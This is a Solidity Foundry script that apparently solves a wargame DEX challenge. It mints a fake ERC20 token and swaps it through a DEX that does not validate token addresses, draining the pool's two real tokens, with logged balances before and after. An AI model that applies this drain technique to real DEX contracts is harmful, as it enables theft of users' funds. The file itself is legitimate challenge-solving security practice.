// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// import "@openzeppelin/contracts/token/ERC20/ERC20.sol";

interface ITarget {
    function token1() external view returns (address);

    function token2() external view returns (address);

    function swap(address from, address to, uint256 amount) external;

    function approve(address spender, uint256 amount) external;

    function balanceOf(
        address token,
        address account
    ) external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);

    function transfer(
        address recipient,
        uint256 amount
    ) external returns (bool);

    function approve(address spender, uint256 amount) external;

    function transferFrom(
        address from,
        address to,
        uint256 amount
    ) external returns (bool);
}

contract MyCustomToken is IERC20 {
    string public name = "MyCustomToken";
    string public symbol = "MCT";
    uint8 public decimals = 18;
    uint256 public totalSupply = 1000 * 10 ** uint256(decimals);
    mapping(address => uint256) public balances;
    mapping(address => mapping(address => uint256)) public allowances;
    address public owner;

    constructor(address msgSender) {
        // owner is PLAYER
        owner = msgSender;
        balances[owner] = totalSupply;
    }

    function balanceOf(
        address account
    ) external view override returns (uint256) {
        return balances[account];
    }

    function transfer(
        address recipient,
        uint256 amount
    ) external override returns (bool) {
        require(balances[msg.sender] >= amount, "Insufficient balance");
        balances[msg.sender] -= amount;
        balances[recipient] += amount;
        return true;
    }

    function approve(address spender, uint256 amount) external override {
        allowances[msg.sender][spender] = amount;
    }

    function transferFrom(
        address from,
        address to,
        uint256 amount
    ) external override returns (bool) {
        uint256 allowed = allowances[from][msg.sender];
        require(allowed >= amount, "Not enough allowance");
        require(balances[from] >= amount, "Insufficient balance");
        allowances[from][msg.sender] = allowed - amount;
        balances[from] -= amount;
        balances[to] += amount;
        return true;
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);
        MyCustomToken myToken = new MyCustomToken(PLAYER);

        uint256 maxUint = type(uint256).max;

        myToken.approve(address(target), maxUint);
        myToken.approve(address(PLAYER), maxUint);
        //  send mytoken to the target contract to enable swap from player

        // exatcly 100 , because initially both tokens in dex have 100 each. And getSwap price formula is amount * tokenA / tokenB

        myToken.transferFrom(PLAYER, address(target), 100);

        IERC20 token1 = IERC20(target.token1());
        IERC20 token2 = IERC20(target.token2());

        console2.log("Initial Balances:");
        console2.log("Token1 balance:", token1.balanceOf(address(INSTANCE)));
        console2.log("Token2 balance:", token2.balanceOf(address(INSTANCE)));

        target.approve(address(target), maxUint);

        target.swap(address(myToken), address(token1), 100);

        target.swap(address(myToken), address(token2), 200);

        console2.log("Balances after drain:");
        console2.log("Token1 balance:", token1.balanceOf(address(INSTANCE)));
        console2.log("Token2 balance:", token2.balanceOf(address(INSTANCE)));

        tearDownBase();
    }
}
